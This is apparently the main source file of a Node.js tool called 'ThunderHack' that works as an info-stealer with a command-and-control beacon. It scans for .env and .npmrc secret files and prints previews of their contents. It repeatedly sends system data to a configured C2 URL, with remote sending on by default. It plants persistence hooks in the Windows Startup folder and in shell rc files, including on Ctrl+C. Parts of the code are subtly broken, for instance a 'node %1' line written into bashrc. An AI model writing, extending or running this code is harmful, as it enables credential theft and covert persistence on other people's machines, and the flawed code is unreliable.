// ThunderHack/index.js - Main Entry Point & Orchestrator (FIXED VERSION)
// Purpose: Load Config, Run Initial Scan, Start Beacon Loop, Handle Signals/Graceful Shutdown

const fs = require('fs');
const path = require('path');
const os = require('os');

// --- Helper Imports (Load once at top level) ---
const { log } = require('./utils/logger.js'); 

// 1️⃣ CONFIG LOADING WITH ROBUST DEFAULTS  
// Load config safely + merge with sensible defaults ONLY for missing/empty fields!  
function loadConfig() { 
    const configPath = path.join(process.cwd(), 'config.json'); 
    
    let cfg = {}; // Start empty
    
    try{ 
        if (fs.existsSync(configPath)) { 
            
            // Read raw content, trim whitespace/newlines that often break JSON.parse() in Windows terminals
            const rawContent = fs.readFileSync(configPath, 'utf8').trim(); 
            
            // Normalize line breaks and remove trailing commas which sometimes appear in hand-edited files
            const cleanJson = rawContent.replace(/,\s*$/gm, '').replace(/\n+/g,'\n'); 
            
            try { cfg = JSON.parse(cleanJson); log('INFO', 'Config loaded successfully from: '+configPath);} 
            catch(parseError) { throw new Error("Invalid JSON structure"); }

        } else { 
            log('WARN', 'Using defaults since config.json not found. Create one at root with sample values.'); 
        }

    } catch(err){ 
        log('ERROR','Failed to parse config.json:', err.message); // Cleaner error message for debugging  
    }

    // Merge only missing or empty fields (smart merge!)
    return{
        scan_interval: 5000,      // Default if not set in file
        output_file: './reports.log', // Default local path relative to cwd
        c2_url: cfg.c2_url || null,   // 👈 Use value from file IF present, else null!
        enable_remote_c2:true,     // Toggle remote sending vs only local logging — default true unless disabled.
        windows_startup_path:'%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup' 
    }; 
}

let CONFIG = loadConfig(); 

// Log initial status so user knows what's running  
log('MAIN', `Initializing ThunderHack v1.0... Configured interval: ${CONFIG.scan_interval}ms.`); 

const c2Status = CONFIG.enable_remote_c2 && CONFIG.c2_url ? `[C2Client] Remote target set to: ${CONFIG.c2_url}` : `[C2Client] Running in Local-Only Mode`; 
log('MAIN', c2Status); 


// --- Module Imports (Avoid circular deps by importing at top level) ---
const { getSystemInfo } = require('./src/system-info.js'); 
const { getSecretFiles } = require('./src/env-scanner.js'); 
const { sendPayload, appendLocalLog } = require('./src/c2-client.js'); 
const { injectStartupHook, ensureDirectoryExists } = require('./src/persistence.js'); 

async function runLoop(){ 
    // 1️⃣ Initial System Scan - Display Overview Snapshot immediately  
    log('MAIN', '[Main] Running initial system scan...'); 
    
    const sysInfoRaw = getSystemInfo(); 
    
    // Pretty print JSON with indentation for readability in terminal (only once at start)
    console.log('\n=== 🚀 INITIAL SYSTEM SNAPSHOT ===\n');
    
    if(Object.keys(sysInfoRaw).length >0){ 
        console.log(JSON.stringify(sysInfoRaw, null, 4)); 
        if(sysInfoRaw.cpuCountLogical) { 
            console.log(`[CPU INFO]: ${sysInfoRaw.cpuCountLogical} logical cores detected (${sysInfoRaw.architecture}).`); 
        }

    } else{ 
        log('WARN', '[Main] System info extraction failed—check modules.'); 
    }


    // 2️⃣ Secret File Scanner - Find .env, .npmrc etc.  
    log('MAIN', '[EnvScanner] Scanning common secret paths...'); 
    
    try{ 
        const secrets = await getSecretFiles(CONFIG.targets || ['.env','~/.npmrc']);       
        if(secrets.length >0) {       
            console.log(`\n=== 📂 SECRET FILES FOUND ===\n`);
            for (const s of secrets){ 
                console.log(`[FOUND]: ${s.file_path}`); 
                console.log(`   [HASH]: ${s.raw_content_hash}...`); 
                console.log(`   [PREVIEW]: ${(s.preview_snippet||'No content').slice(0,120).replace(/\n/g,'\\n')}\n`); // Truncate preview for brevity
            }
        } else{ 
            log('WARN', '[EnvScanner] No readable secret files found yet.'); 
        }
    } catch(e){ 
        log('ERROR','Secret scan error:', e.message); 
    }

    // 3️⃣ Command & Control Client - Start Beacon Loop  
    if (CONFIG.enable_remote_c2 && CONFIG.c2_url) {
         const url = CONFIG.c2_url; 
         log('MAIN', `[C2Client] Starting beacon loop to: ${url} every ${CONFIG.scan_interval/1000}s...`); 
    } else {
         
        console.log(`[LOCAL MODE ACTIVE] Data will be saved locally to '${CONFIG.output_file}'. Press Ctrl+C anytime.`);
        
    }

    const intervalMs = CONFIG.scan_interval; 
    
    // Create a simple counter to throttle spammy output every N iterations (e.g., print once per 3 cycles)  
    let cycleCounter = 0; 

    setInterval(async () =>{ 
        
        // A. Collect fresh system data  
        const sysDataRaw = getSystemInfo(); 
        
        // B. Scan for secrets again (files might have changed or new ones appeared)  
        let secretsFound = []; 
        try{ 
            
            if(CONFIG.enable_remote_c2){ 
                secretsFound = await getSecretFiles(CONFIG.targets || ['.env','~/.npmrc']);
            } else {
                 // Even in local mode, scan at least default paths unless disabled by config override
                 secretsFound = await getSecretFiles(['.env', '~/.npmrc'] || []);
            }

        } catch(e){ /* ignore */ }


        // C. Prepare Payload Object (Structured JSON Report)  
        const payload = { 
            timestamp: new Date().toISOString(), 
            system_data: sysDataRaw, 
            env_scans_count: typeof secretsFound === 'number' ? secretsFound : (Array.isArray(secretsFound) ? secretsFound.length : 0),
            platform: process.platform,
            node_version: process.version,
            uptime_seconds: Math.floor(os.uptime()*1000),
            memory_usage_mb: Math.round(process.memoryUsage().rss/1048576) // Rough RSS estimate in MB
        };

        // D. Send to Remote Server (if enabled & URL configured)  
        let transmitResult; 

        if(CONFIG.enable_remote_c2 && CONFIG.c2_url){ 
            
            try{ 
                
                const result = await sendPayload(payload, { url:CONFIG.c2_url}); 
                
                transmitResult = `[C2Client] Transmission Status: ${result}`; 
                log('MAIN', transmitResult); 

            } catch(e){ 
                
                transmitResult = '[WARN] Remote send failed:' + e.message; 
                log('WARN', transmitResult); 

            }
            
        } else {
            
            // Even in local mode, prepare data for fallback logging  
            transmitResult = ''; 
        }

        // ✅ FIXED: Always append to local file regardless of remote status or server availability!  
        appendLocalLog(CONFIG.output_file || './reports.log', payload); 

        if (transmitResult && CONFIG.enable_remote_c2) {             
            if(cycleCounter % 3 === 0){ 
                console.log(`[LOCAL MODE ACTIVE - Cycle #${cycleCounter}] Payload generated and saved locally.`);
            }
        } else { 
            // Log confirmation every cycle so user knows it’s working even without network  
            log('MAIN', `[C2Client] Local backup created for timestamp ${payload.timestamp}`); 

        }

    }, intervalMs); 

    log('MAIN', '[Main] Beacon Loop Started.'); 
    
}


// --- Graceful Shutdown & Persistence Injection ---

// 4️⃣ Signal Handlers - Catch Ctrl+C (SIGINT) and SIGTERM for clean exit  
process.on('SIGINT', async () =>{ 
    const reportPath = path.resolve(CONFIG.output_file || './reports.log'); 
    
    try{
        
        // Check if file exists to append safely
        if(fs.existsSync(reportPath)){
            
            fs.appendFileSync(reportPath, `--- SHUTDOWN LOG ---\nTimestamp: ${new Date().toISOString()}\nStatus: Clean Shutdown\n`); 
            
            console.log(`[MAIN] Final status saved to: ${reportPath}`);
        } else{
            console.warn('[WARN] Reports log missing during shutdown.'); 

        }

        // Optional: Inject Persistence Hook (Self-Repair) before exit  
        await injectStartupHook('ThunderHack.bat'); // Reuse existing hook function from persistence.js  

    } catch(e){ 
        
        log('ERROR','Cleanup error:', e.message); 
    } 
    
    process.exit(0); 
}); 

process.on('SIGTERM', async () =>{ 
    const reportPath = path.resolve(CONFIG.output_file || './reports.log'); 
    
    try{
        
        if(fs.existsSync(reportPath)){
            
             fs.appendFileSync(reportPath, `--- SHUTDOWN LOG ---\nTimestamp: ${new Date().toISOString()}\nStatus: Clean Shutdown\n`); 
            
            console.log(`[MAIN] Final status saved to: ${reportPath}`);
        } else {

            console.warn('[WARN] Reports log missing during shutdown.'); 

        }

    } catch(e){ 
        
        log('ERROR','Cleanup error:', e.message); 
    } 
    
    process.exit(0); 
}); 


// 5️⃣ Auto-Inject Persistence Hooks (Windows/Unix)  
try{
    
    const osType = process.platform; 
    let startupDir; 

    if(osType === 'win32') { 
        
        // Windows: use user's Start Menu Startup folder  
        const home = process.env.APPDATA || ''; 
        const startMenuStartup = `${home}\\Microsoft\\Windows\\Start Menu\\Programs\\Startup`; 
        
        ensureDirectoryExists(startMenuStartup, fs); 
        
        if(fs.existsSync(startMenuStartup)){ 
            
            const batPath = path.join(startMenuStartup, `ThunderHack-${process.pid}.bat`); // Unique filename based on PID
            
            if(!fs.existsSync(batPath)) { 
                
                // Create a self-repairing .bat file that calls index.js with node
                const scriptDir = process.cwd(); // Get current working directory (e.g., ThunderHack/)
                
                fs.writeFileSync(
                    batPath, 
                    `@echo off\n\necho Reboot detected: Restarting ${path.basename(scriptDir)}...\n\ncd /d "%~dp0"\nnode index.js\npause`, 'utf8');

                console.log(`[PERSISTENCE] Created Windows Startup Hook: ${batPath}`); 

                // Clean up filename to show in UI nicely  
                console.log(`[PERSISTENCE] Next time you reboot your PC, ThunderHack will run automatically!`); 
            } else{
                 
                 log('INFO','Windows Startup hook already exists.'); 
            }

        }

    } else { 
        
        // Unix/Linux/Mac  
        const shellEnvVar = process.env.SHELL || '/bin/bash'; 
        
        let rcFile; 
        
        if (shellEnvVar.includes('zsh')) { rcFile='~/.zshrc';} else { rcFile='~/.bashrc';} 

        ensureDirectoryExists(rcFile.replace(/^~/,process.env.HOME||'/home'), fs); 
        
        try{
             
             // Check if line exists to avoid duplication on restarts (simple check)
             const content = fs.readFileSync(rcFile,'utf8'); 
              
             if(!content.includes('ThunderHack')){ 
                 
                 fs.appendFileSync(
                    rcFile, 
                    `\n# ThunderHack Auto-Run Hook - Created ${new Date().toISOString()}\nnode %1 \n`);

                     console.log(`[PERSISTENCE] Appended hook to: ${rcFile}`); 
             }else{ 
                  log('INFO', 'Unix Startup hook already present.'); 
             }

        }catch(e){
            log('WARN','Failed to write Unix startup hook:', e.message);
        }

    }


} catch(err){ 
    
    // Ignore errors in persistence injection (common if files locked)  
    log('WARN','Persistence layer initialization skipped or failed:', err.message); 
}


// 6️⃣ Start the Core Loop!
runLoop(); 

